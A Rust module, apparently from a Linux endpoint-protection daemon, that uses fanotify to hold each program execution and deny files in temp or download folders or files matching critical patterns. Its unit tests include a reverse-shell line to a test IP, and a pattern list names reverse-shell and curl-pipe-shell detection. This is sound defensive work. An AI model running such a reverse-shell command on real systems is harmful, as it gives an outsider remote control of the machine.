//! Çalıştırma denetimi (yalnız `calistirma_politikasi = engelle`):
//! fanotify `FAN_OPEN_EXEC_PERM` ile her `execve` çekirdekte BEKLETİLİR,
//! Kargu izin/ret yanıtı verir.
//!
//! Karar kuralları ([`karar`]):
//! * Sistem yolları (/usr, /bin, /sbin, /lib*, /opt, /snap) → hemen izin
//!   (yalnız root yazabilir; dosya okunmaz, gecikme ~mikrosaniye).
//! * Geçici dizinler ve İndirilenler → izin listesinde (sha256) değilse RET.
//! * Diğer yerler (ev dizini, ~/.local/bin, derleme çıktıları) → içerik
//!   taranır; kritik kalıp (ters kabuk, curl|sh, gizlenmiş yük çalıştırma,
//!   ld.so.preload) varsa RET.
//!
//! Hata toleransı: karar fonksiyonu panik ederse ya da dosya okunamazsa
//! İZİN verilir (fail-open) — sistemin kilitlenmesi daha büyük risk.
//! Kargu ölürse fanotify fd'si kapanır, çekirdek bekleyenlerin hepsine izin
//! verir. YZ bu yolda hiç beklenmez (gecikme bütçesi).

use crate::izin::Izinler;
use crate::olay::{Olay, Tur};
use crate::proc::{self, Surec};
use crate::tara;
use serde_json::json;
use std::sync::mpsc::Sender;
use std::sync::{Arc, RwLock};

const FAN_CLOEXEC: u32 = 0x0000_0001;
const FAN_CLASS_CONTENT: u32 = 0x0000_0004;
const FAN_UNLIMITED_QUEUE: u32 = 0x0000_0010;
const FAN_MARK_ADD: u32 = 0x0000_0001;
const FAN_MARK_MOUNT: u32 = 0x0000_0010;
/// Süperblok işareti (Linux ≥ 4.20): bağlama noktasına ve bağlama ad alanına
/// bağlı değildir. systemd'nin servise verdiği özel ad alanındaki kopyalar,
/// kullanıcı ad alanı (`unshare -Urm`, bwrap) kopyaları ve bind mount'lar aynı
/// dosya sistemini paylaştığı için hepsi kapsanır.
const FAN_MARK_FILESYSTEM: u32 = 0x0000_0100;

/// Çalıştırmanın denetleneceği dosya sistemlerinin bağlama noktaları.
pub const SABIT_NOKTALAR: &[&str] = &["/", "/tmp", "/home", "/var/tmp", "/dev/shm", "/run/user"];
/// Bu önekler altında sonradan bağlanan dosya sistemleri de işaretlenir.
const DINAMIK_ONEKLER: &[&str] = &["/run/user/", "/media/", "/run/media/", "/mnt/", "/home/", "/tmp/", "/var/tmp/"];
/// İşaretlenmeyen dosya sistemi türleri: sözde dosya sistemleri ve FUSE
/// (FUSE'da içerik okuması kullanıcı süreci tarafından süresiz bekletilebilir;
/// bu da tüm çalıştırmaları kilitlerdi).
const ATLANAN_TURLER: &[&str] = &[
    "proc", "sysfs", "cgroup", "cgroup2", "devpts", "securityfs", "debugfs", "tracefs", "pstore", "bpf",
    "configfs", "fusectl", "mqueue", "hugetlbfs", "autofs", "binfmt_misc", "efivarfs", "nsfs", "rpc_pipefs",
];
const FAN_OPEN_EXEC_PERM: u64 = 0x0004_0000;
const FAN_ALLOW: u32 = 0x01;
const FAN_DENY: u32 = 0x02;

const KRITIK: &[&str] = &["dev_tcp", "ters_kabuk_kalibi", "curl_pipe_sh", "base64_calistirma", "ld_so_preload", "uzanti_yaniltici"];

#[derive(Debug, PartialEq)]
pub enum Karar {
    Izin,
    Ret(Vec<&'static str>),
}

/// Saf karar fonksiyonu: `oku` dosyanın (sha256, rapor) bilgisini getirir;
/// yalnız gerekirse çağrılır.
pub fn karar(
    yol: &str,
    gecici_aygit: bool,
    izin: &Izinler,
    oku: impl FnOnce() -> Option<(Option<String>, tara::DosyaRaporu)>,
) -> Karar {
    if proc::sistem_yolu_mu(yol) && !gecici_aygit {
        return Karar::Izin;
    }
    let gecici = proc::gecici_mi(yol) || gecici_aygit;
    let riskli_yer = gecici || proc::indirme_dizininde_mi(yol);
    let Some((ozet, rapor)) = oku() else { return Karar::Izin };
    if ozet.as_ref().is_some_and(|h| izin.dosya.contains(h)) {
        return Karar::Izin;
    }
    // İkililerde dizge kalıpları (ör. güvenlik araçlarının içindeki "/dev/tcp/")
    // engellemek için fazla gürültülü: ELF yalnız yeri ya da yanıltıcı uzantısı
    // yüzünden reddedilir; dizge işaretleri dosya olayında uyarı olarak kalır.
    let mut neden: Vec<&'static str> = rapor
        .isaretler
        .iter()
        .copied()
        .filter(|i| KRITIK.contains(i) && (!rapor.tur.elf || *i == "uzanti_yaniltici"))
        .collect();
    if riskli_yer {
        neden.insert(0, if gecici { "gecici_dizin" } else { "indirme_dizini" });
    }
    if neden.is_empty() {
        Karar::Izin
    } else {
        for i in rapor.isaretler.iter().copied() {
            if !neden.contains(&i) && i != "calistirilabilir" {
                neden.push(i);
            }
        }
        Karar::Ret(neden)
    }
}

pub struct CalistirmaDenetcisi {
    gonder: Sender<Olay>,
    izinler: Arc<RwLock<Izinler>>,
}

impl CalistirmaDenetcisi {
    pub fn yeni(gonder: Sender<Olay>, izinler: Arc<RwLock<Izinler>>) -> Self {
        CalistirmaDenetcisi { gonder, izinler }
    }

    pub fn calis(self) {
        let fd = unsafe {
            libc::fanotify_init(
                FAN_CLOEXEC | FAN_CLASS_CONTENT | FAN_UNLIMITED_QUEUE,
                (libc::O_RDONLY | libc::O_LARGEFILE | libc::O_CLOEXEC) as u32,
            )
        };
        if fd < 0 {
            let e = std::io::Error::last_os_error();
            let _ = self.gonder.send(Olay::yeni(
                Tur::KalkanDurumu,
                "fanotify",
                format!("Çalıştırma denetimi başlatılamadı (engelle politikası etkisiz): {e}"),
                json!({"hata": e.to_string()}),
            ));
            return;
        }
        let mut isaretler = Isaretler::default();
        isaretler.esitle(fd);
        if isaretler.aygitlar.is_empty() {
            let _ = self.gonder.send(
                Olay::yeni(Tur::KalkanDurumu, "fanotify", "Çalıştırma denetimi hiçbir dosya sistemine kurulamadı", json!({}))
                    .isaret("izleme_kaybi"),
            );
            unsafe { libc::close(fd) };
            return;
        }
        self.saglik_bildir(&isaretler);
        // Yeni bağlamalar (oturum açınca /run/user/<uid>, USB bellek): mountinfo
        // değişince POLLPRI gelir; yeni dosya sistemleri işaretlenir.
        let mountinfo = std::fs::File::open("/proc/self/mountinfo").ok();
        let mut tampon = vec![0u8; 4096 * 4];
        loop {
            use std::os::fd::AsRawFd;
            let mut pf = [
                libc::pollfd { fd, events: libc::POLLIN, revents: 0 },
                libc::pollfd { fd: mountinfo.as_ref().map(|f| f.as_raw_fd()).unwrap_or(-1), events: libc::POLLPRI, revents: 0 },
            ];
            if unsafe { libc::poll(pf.as_mut_ptr(), 2, -1) } <= 0 {
                continue;
            }
            if pf[1].revents & (libc::POLLPRI | libc::POLLERR) != 0 {
                let once = isaretler.aygitlar.len();
                isaretler.esitle(fd);
                if isaretler.aygitlar.len() != once {
                    self.saglik_bildir(&isaretler);
                }
            }
            if pf[0].revents & libc::POLLIN == 0 {
                continue;
            }
            let n = unsafe { libc::read(fd, tampon.as_mut_ptr().cast(), tampon.len()) };
            if n <= 0 {
                continue;
            }
            let n = n as usize;
            let mut o = 0usize;
            while o + 24 <= n {
                let uz = u32::from_ne_bytes(tampon[o..o + 4].try_into().unwrap()) as usize;
                let maske = u64::from_ne_bytes(tampon[o + 8..o + 16].try_into().unwrap());
                let efd = i32::from_ne_bytes(tampon[o + 16..o + 20].try_into().unwrap());
                let pid = i32::from_ne_bytes(tampon[o + 20..o + 24].try_into().unwrap());
                if uz < 24 {
                    break;
                }
                o += uz;
                if efd < 0 {
                    continue;
                }
                let izin_ver = if maske & FAN_OPEN_EXEC_PERM != 0 {
                    std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| self.degerlendir(efd, pid, &isaretler.gecici))).unwrap_or(true)
                } else {
                    true
                };
                let yanit_ = [efd.to_ne_bytes(), (if izin_ver { FAN_ALLOW } else { FAN_DENY }).to_ne_bytes()].concat();
                unsafe {
                    libc::write(fd, yanit_.as_ptr().cast(), yanit_.len());
                    libc::close(efd);
                }
            }
        }
    }

    /// İşaret durumunu bildirir. Süperblok işareti konamayan (bağlama işaretine
    /// düşülen) dosya sistemi varsa ve kargud özel bir bağlama ad alanındaysa
    /// engel o dosya sistemlerinde ana sistemdeki çalıştırmaları görmeyebilir.
    fn saglik_bildir(&self, i: &Isaretler) {
        let ozel_ad_alani = std::fs::read_link("/proc/self/ns/mnt").ok() != std::fs::read_link("/proc/1/ns/mnt").ok();
        let mut o = Olay::yeni(
            Tur::KalkanDurumu,
            "fanotify",
            format!(
                "Çalıştırma denetimi {} dosya sisteminde etkin ({} süperblok, {} bağlama işareti)",
                i.aygitlar.len(),
                i.aygitlar.len() - i.baglama.len(),
                i.baglama.len()
            ),
            json!({"suberblok": i.aygitlar.len() - i.baglama.len(), "baglama": i.baglama, "ozel_ad_alani": ozel_ad_alani}),
        );
        if !i.baglama.is_empty() && ozel_ad_alani {
            o.baslik = format!(
                "Çalıştırma denetimi şu yerlerde yalnız Kargu'nun kendi bağlama ad alanında etkili olabilir: {}",
                i.baglama.join(", ")
            );
            o = o.isaret("izleme_kaybi");
        }
        let _ = self.gonder.send(o);
    }

    fn degerlendir(&self, efd: i32, pid: i32, gecici_aygitlar: &std::collections::HashSet<u64>) -> bool {
        let yol = std::fs::read_link(format!("/proc/self/fd/{efd}")).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        if yol.is_empty() {
            return true;
        }
        let izin = self.izinler.read().map(|i| i.clone()).unwrap_or_default();
        // Özet, çalıştırılan dosyanın olay fd'sinden hesaplanır ve olayda da o
        // kullanılır (yol anahtarlı önbellek ya da adla yeniden açma başka bir
        // dosyanın özetini getirebilir; "izin ver" yanlış dosyaya izin verirdi).
        let mut efd_ozet: Option<String> = None;
        let gecici_aygit = {
            let mut st: libc::stat = unsafe { std::mem::zeroed() };
            let r = unsafe { libc::fstat(efd, &mut st) };
            r == 0 && gecici_aygitlar.contains(&st.st_dev)
        };
        let k = karar(&yol, gecici_aygit, &izin, || {
            // Olay fd'si üzerinden oku (yeniden açmak yarış yaratır ve exec izni ister).
            use std::os::fd::FromRawFd;
            let dup = unsafe { libc::dup(efd) };
            if dup < 0 {
                return None;
            }
            let mut f = unsafe { std::fs::File::from_raw_fd(dup) };
            let r = tara::rapor(&yol, &mut f).ok()?;
            let ozet = crate::sha256::dosya_ozeti(&mut f, 64 * 1024 * 1024);
            efd_ozet = ozet.clone();
            Some((ozet, r))
        });
        match k {
            Karar::Izin => true,
            Karar::Ret(isaretler) => {
                let ozet = efd_ozet;
                let s = Surec::oku(pid);
                let o = Olay::yeni(
                    Tur::CalistirmaEngellendi,
                    yol.clone(),
                    format!("{} çalıştırılması engellendi", yol.rsplit('/').next().unwrap_or(&yol)),
                    json!({"yol": yol, "sha256": ozet, "baslatan": s.as_ref().map(Surec::json),
                           "agac": s.as_ref().map(|s| proc::agac_json(&proc::atalar(s.pid, 5)))}),
                )
                .isaretler(isaretler);
                let _ = self.gonder.send(o);
                false
            }
        }
    }
}

/// İşaretlenmiş dosya sistemleri.
#[derive(Default)]
struct Isaretler {
    /// İşaretlenen dosya sistemlerinin aygıt numaraları.
    aygitlar: std::collections::HashSet<u64>,
    /// Süperblok işareti konamayıp bağlama işaretine düşülen noktalar.
    baglama: Vec<String>,
    /// Yalnız geçici dizin olarak kullanılan ayrı dosya sistemleri (kök/ev
    /// dosya sisteminden farklı tmpfs'ler): buradaki dosya, yolu nasıl
    /// görünürse görünsün geçici sayılır.
    gecici: std::collections::HashSet<u64>,
}

impl Isaretler {
    fn esitle(&mut self, fd: i32) {
        use std::os::unix::fs::MetadataExt;
        let dev = |p: &str| std::fs::metadata(p).ok().map(|m| m.dev());
        let kalici = [dev("/"), dev("/home"), dev("/usr")];
        let mut gecici_noktalar: Vec<String> = ["/tmp", "/var/tmp", "/dev/shm"].iter().map(|s| s.to_string()).collect();
        if let Ok(rd) = std::fs::read_dir("/run/user") {
            gecici_noktalar.extend(rd.flatten().map(|e| e.path().to_string_lossy().into_owned()));
        }
        self.gecici = gecici_noktalar
            .iter()
            .filter_map(|p| dev(p))
            .filter(|d| !kalici.contains(&Some(*d)))
            .collect();
        let mut noktalar: Vec<String> = SABIT_NOKTALAR.iter().map(|s| s.to_string()).collect();
        noktalar.extend(dinamik_noktalar(&std::fs::read_to_string("/proc/self/mountinfo").unwrap_or_default()));
        for n in noktalar {
            let Ok(md) = std::fs::metadata(&n) else { continue };
            if !md.is_dir() || self.aygitlar.contains(&md.dev()) {
                continue;
            }
            let Ok(c) = std::ffi::CString::new(n.as_str()) else { continue };
            let isaretle = |bayrak: u32| unsafe {
                libc::fanotify_mark(fd, FAN_MARK_ADD | bayrak, FAN_OPEN_EXEC_PERM, libc::AT_FDCWD, c.as_ptr()) == 0
            };
            if isaretle(FAN_MARK_FILESYSTEM) {
                self.aygitlar.insert(md.dev());
            } else if isaretle(FAN_MARK_MOUNT) {
                self.aygitlar.insert(md.dev());
                self.baglama.push(n);
            }
        }
    }
}

/// mountinfo'dan, izlenen önekler altındaki (FUSE ve sözde dosya sistemleri
/// dışındaki) bağlama noktaları.
pub fn dinamik_noktalar(mountinfo: &str) -> Vec<String> {
    mountinfo
        .lines()
        .filter_map(|satir| {
            let (sol, sag) = satir.split_once(" - ")?;
            let nokta = sol.split_whitespace().nth(4)?;
            let tur = sag.split_whitespace().next()?;
            let nokta = nokta.replace("\\040", " ");
            let uygun = DINAMIK_ONEKLER.iter().any(|o| nokta.starts_with(o))
                && !tur.starts_with("fuse")
                && !ATLANAN_TURLER.contains(&tur);
            uygun.then_some(nokta)
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rapor(yol: &str, icerik: &[u8]) -> Option<(Option<String>, tara::DosyaRaporu)> {
        Some((Some(crate::sha256::ozet(icerik)), tara::icerik_raporu(yol, icerik, icerik.len() as u64, true)))
    }

    #[test]
    fn dinamik_bagalamalar() {
        let m = "\
36 1 8:2 / / rw,relatime shared:1 - ext4 /dev/sda2 rw
90 36 0:50 / /run/user/1000 rw,nosuid shared:60 - tmpfs tmpfs rw,size=1M
91 90 0:51 / /run/user/1000/doc rw shared:61 - fuse.portal portal rw
92 36 8:17 / /media/ogrenci/USB\\040BELLEK rw shared:62 - vfat /dev/sdb1 rw
93 36 0:5 / /proc rw - proc proc rw
";
        assert_eq!(dinamik_noktalar(m), vec!["/run/user/1000".to_string(), "/media/ogrenci/USB BELLEK".to_string()]);
    }

    #[test]
    fn kararlar() {
        let i = Izinler::default();
        assert_eq!(karar("/usr/bin/ls", false, &i, || panic!("sistem yolu okunmamalı")), Karar::Izin);
        assert!(matches!(karar("/tmp/x", false, &i, || rapor("/tmp/x", b"\x7fELF")), Karar::Ret(_)));
        assert_eq!(karar("/home/a/proje/target/debug/app", false, &i, || rapor("/x", b"\x7fELF zararsiz")), Karar::Izin);
        // içinde kalıp dizgesi olan ikili (ör. kargu'nun kendisi) ev dizininde engellenmez
        assert_eq!(karar("/home/a/bin/arac", false, &i, || rapor("/home/a/bin/arac", b"\x7fELF\0\0/dev/tcp/\0bash -i\0")), Karar::Izin);
        assert!(matches!(karar("/home/a/fatura.pdf", false, &i, || rapor("/home/a/fatura.pdf", b"\x7fELF\0")), Karar::Ret(_)));
        assert!(matches!(
            karar("/home/a/.local/bin/x", false, &i, || rapor("/x", b"#!/bin/sh\nbash -i >& /dev/tcp/1.2.3.4/1 0>&1")),
            Karar::Ret(v) if v.contains(&"dev_tcp")
        ));
        let izinli = Izinler::ayristir(&format!("dosya {}", crate::sha256::ozet(b"\x7fELF")));
        assert_eq!(karar("/tmp/x", false, &izinli, || rapor("/tmp/x", b"\x7fELF")), Karar::Izin);
        // okunamayan dosya: fail-open
        assert_eq!(karar("/tmp/y", false, &i, || None), Karar::Izin);
        // ad alanı kopyasından gelen, yolu sistem yolu gibi görünen ama geçici
        // dosya sistemindeki dosya
        assert!(matches!(karar("/usr/bin/true", true, &i, || rapor("/usr/bin/true", b"\x7fELF")), Karar::Ret(v) if v[0] == "gecici_dizin"));
    }
}
